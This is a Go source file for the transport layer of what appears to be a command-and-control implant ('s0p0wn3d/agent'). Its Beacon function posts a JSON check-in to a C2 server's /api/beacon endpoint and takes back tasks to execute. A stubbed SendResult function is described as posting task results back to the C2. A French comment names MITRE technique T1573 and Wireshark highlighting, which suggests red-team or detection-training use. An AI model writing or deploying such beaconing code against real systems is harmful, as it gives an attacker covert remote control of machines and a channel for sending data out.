package transport

import (
	"bytes"
	"encoding/json"
	"net/http"
	"time"

	"s0p0wn3d/agent/internal/protocol"
)

// Un seul client réutilisé — vague de connexions HTTP 30s,
// User-Agent standard, TLS 1.3, à surligner dans Wireshark (T1573).
var client = &http.Client{Timeout: 10 * time.Second}

func Beacon(c2url string, b protocol.Beacon) ([]protocol.Task, error) {
	body, _ := json.Marshal(b)
	resp, err := client.Post(c2url+"/api/beacon", "application/json", bytes.NewReader(body))
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	var tasks []protocol.Task
	json.NewDecoder(resp.Body).Decode(&tasks)
	return tasks, nil
}

func SendResult(sid string, t protocol.Task, res protocol.TaskResult) {
	// POST c2url/api/result avec {t: t, r: res} signé/déchiffré
}
